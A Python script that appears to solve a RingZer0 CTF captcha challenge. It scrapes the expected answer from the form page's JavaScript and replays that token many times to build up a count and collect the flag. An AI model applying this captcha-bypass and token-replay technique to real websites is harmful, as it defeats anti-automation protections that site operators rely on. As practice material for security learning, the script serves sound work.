#!/usr/bin/env python3
import re
import sys
import time
from http.cookiejar import CookieJar
from urllib.parse import urlencode, urljoin
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = "http://challenges.ringzer0ctf.com:10138/"
FORM = urljoin(BASE, "form1.php")
SUBMIT = urljoin(BASE, "captcha1.php")
TOKEN_RE = re.compile(r'if \(A == "([^"]+)"\)')
IMG_RE = re.compile(r'<img[^>]+src="([^"]+)"', re.I)
COUNT_RE = re.compile(r"You now(?: have)?\s+(\d+)", re.I)
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}./+=:-]+")


def open_req(opener, url, data=None, referer=None):
    headers = {"User-Agent": "captcha-i-token-reuse-test/1.0", "Accept": "*/*"}
    if referer:
        headers["Referer"] = referer
    body = None
    if data is not None:
        body = urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    resp = opener.open(Request(url, data=body, headers=headers), timeout=8)
    raw = resp.read()
    return raw.decode("utf-8", "replace")


def main():
    rounds = int(sys.argv[1]) if len(sys.argv) > 1 else 12
    jar = CookieJar()
    opener = build_opener(HTTPCookieProcessor(jar))
    form = open_req(opener, FORM)
    token = TOKEN_RE.search(form).group(1)
    img = urljoin(FORM, IMG_RE.search(form).group(1))
    open_req(opener, img, referer=FORM)
    print(f"token={token}")
    for i in range(1, rounds + 1):
        text = open_req(opener, SUBMIT, data={"captcha": token}, referer=FORM)
        count_m = COUNT_RE.search(text)
        flags = sorted(set(FLAG_RE.findall(text)))
        print(f"post={i} count={count_m.group(1) if count_m else None} flags={flags} len={len(text)} snippet={text[-220:]!r}")
        time.sleep(0.05)
    return 0


if __name__ == "__main__":
    sys.exit(main())
